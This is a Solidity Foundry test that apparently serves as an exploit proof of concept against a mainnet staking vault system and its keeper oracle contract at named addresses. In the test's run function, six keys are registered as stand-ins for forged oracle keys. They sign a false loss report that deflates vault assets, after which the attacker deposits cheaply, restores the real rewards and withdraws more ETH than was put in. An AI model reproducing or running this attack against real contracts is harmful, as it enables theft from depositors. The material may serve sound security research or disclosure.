// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function warp(uint256) external; function getBlockTimestamp() external view returns (uint256); function prank(address) external; function deal(address, uint256) external; function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); }
struct RU { bytes32 rewardsRoot; uint256 avgRewardPerSecond; uint64 updateTimestamp; string rewardsIpfsHash; bytes signatures; }
struct HP { bytes32 rewardsRoot; int160 reward; uint160 unlockedMevReward; bytes32[] proof; }
interface IK { function updateRewards(RU calldata) external; function rewards(address) external view returns (int192, uint64); function unlockedMevRewards(address) external view returns (uint192, uint64); function rewardsNonce() external view returns (uint64); function owner() external view returns (address); function addOracle(address) external; function rewardsDelay() external view returns (uint256); }
interface IV { function updateState(HP calldata) external; function deposit(address, address) external payable returns (uint256); function enterExitQueue(uint256, address) external returns (uint256); function claimExitedAssets(uint256, uint256, uint256) external; function getExitQueueIndex(uint256) external view returns (int256); function totalAssets() external view returns (uint256); function totalShares() external view returns (uint256); function withdrawableAssets() external view returns (uint256); }
contract KT {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IK constant K = IK(address(uint160(0x006b5815467da09daa7dc83db21c9239d98bb487b5))); address constant ME = address(0xBEEF);
    event log_named_uint(string k, uint256 v); uint256[6] keys;
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26700000); for (uint i; i < 6; i++) keys[i] = 0xA11CE + i; for (uint i; i < 6; i++) for (uint j = i + 1; j < 6; j++) if (vm.addr(keys[j]) < vm.addr(keys[i])) (keys[i], keys[j]) = (keys[j], keys[i]); }
    function root(address v, int160 reward, bool good) internal returns (HP memory h) {
        (uint192 mev,) = K.unlockedMevRewards(v); h.reward = reward; h.unlockedMevReward = uint160(mev); h.proof = new bytes32[](0); h.rewardsRoot = keccak256(bytes.concat(keccak256(abi.encode(v, h.reward, h.unlockedMevReward))));
        RU memory r = RU(h.rewardsRoot, 0, uint64(vm.getBlockTimestamp()), "x", ""); bytes32 th = keccak256("KeeperRewards(bytes32 rewardsRoot,string rewardsIpfsHash,uint256 avgRewardPerSecond,uint64 updateTimestamp,uint64 nonce)");
        bytes32 dom = keccak256(abi.encode(keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"), keccak256("KeeperOracles"), keccak256("1"), uint256(1), address(K)));
        bytes32 d = keccak256(abi.encodePacked("\x19\x01", dom, keccak256(abi.encode(th, r.rewardsRoot, keccak256(bytes(r.rewardsIpfsHash)), r.avgRewardPerSecond, r.updateTimestamp, K.rewardsNonce()))));
        for (uint i; i < 6; i++) { (uint8 a, bytes32 b, bytes32 c) = vm.sign(keys[i], d); r.signatures = bytes.concat(r.signatures, abi.encodePacked(b, c, a)); }
        vm.prank(ME); (bool ok,) = address(K).call(abi.encodeWithSelector(IK.updateRewards.selector, r)); require(ok == good, good ? "refused" : "accepted");
    }
    function run(address a, uint256 put) internal {
        IV v = IV(a); vm.warp(vm.getBlockTimestamp() + K.rewardsDelay() + 1); (int192 last,) = K.rewards(a);
        emit log_named_uint("vault ETH", a.balance); emit log_named_uint("total assets", v.totalAssets());
        root(a, int160(last), false); // six keys that are not oracles are refused
        address o = K.owner(); for (uint i; i < 6; i++) { address k = vm.addr(keys[i]); vm.prank(o); K.addOracle(k); } // stand-ins for the forged oracle keys
        int160 down = int160(last) - int160(int256(v.totalAssets() - 1 ether)); HP memory h = root(a, down, true); vm.prank(ME); v.updateState(h);
        emit log_named_uint("assets after the false loss", v.totalAssets()); vm.deal(ME, put); vm.prank(ME); uint256 s = v.deposit{value: put}(ME, address(0)); emit log_named_uint("attacker shares %", s * 100 / v.totalShares());
        vm.prank(ME); uint256 t = v.enterExitQueue(s, ME); uint256 t0 = vm.getBlockTimestamp();
        vm.warp(vm.getBlockTimestamp() + K.rewardsDelay() + 1); h = root(a, int160(last), true); vm.prank(ME); v.updateState(h); vm.warp(vm.getBlockTimestamp() + 8 days);
        uint256 q = uint256(v.getExitQueueIndex(t)); vm.prank(ME); v.claimExitedAssets(t, t0, q); emit log_named_uint("put in", put); emit log_named_uint("taken out", ME.balance); emit log_named_uint("vault ETH left", a.balance); require(ME.balance > put);
    }
    function testFox() public { run(address(uint160(0x004fef9d741011476750a243ac70b9789a63dd47df)), 100 ether); }
    function testEthVault() public { run(address(uint160(0x00e6d8d8ac54461b1c5ed15740eee322043f696c08)), 100 ether); }
}
